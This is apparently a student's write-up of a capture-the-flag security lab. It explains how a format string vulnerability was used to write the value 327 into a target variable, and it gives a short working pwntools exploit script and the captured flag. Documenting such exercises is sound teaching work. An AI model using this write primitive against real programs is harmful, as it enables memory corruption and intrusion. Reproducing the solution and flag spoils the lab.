# Write Specific Value

## Context

On this one the goal was also to write on the memory, but the only difference was that I had to write an specific value.

## How did I got the flag

I basically used the same code as the past challenge, just used the tip given on the README, which says that I can write as many characters I want. After that I looked into the given code, which estabilished that target has to be equal to 327 to give me the flag, so I just changed the message (payload), as the target_address had 4 bytes, I added b'%323x' which wrote 323 characters, and then the sever gave me the flag.

```python
from pwn import *

SERVER = "challenges.pedroadao.org"
PORT = 25194

s = remote(SERVER, PORT, timeout=9999) # Estabilish the connection.

elf = ELF("/home/gustavo17/Documents/Segurança de Software (VSDD)/LAB 7/04_match_value")
target_address = elf.symbols['target']

# Uso o p32() para inverter o endereço.
msg = p32(target_address) + b'%323x' + b'%7$n'   # Little-endian Em x86 o byte menos siguinificativo vem primeiro, então o endereço fica invertido.

s.sendline(msg)
resposta = s.recvall()

print(resposta)
```

## Flag

SSof{And_you_can_Write_Whatever_you_Want}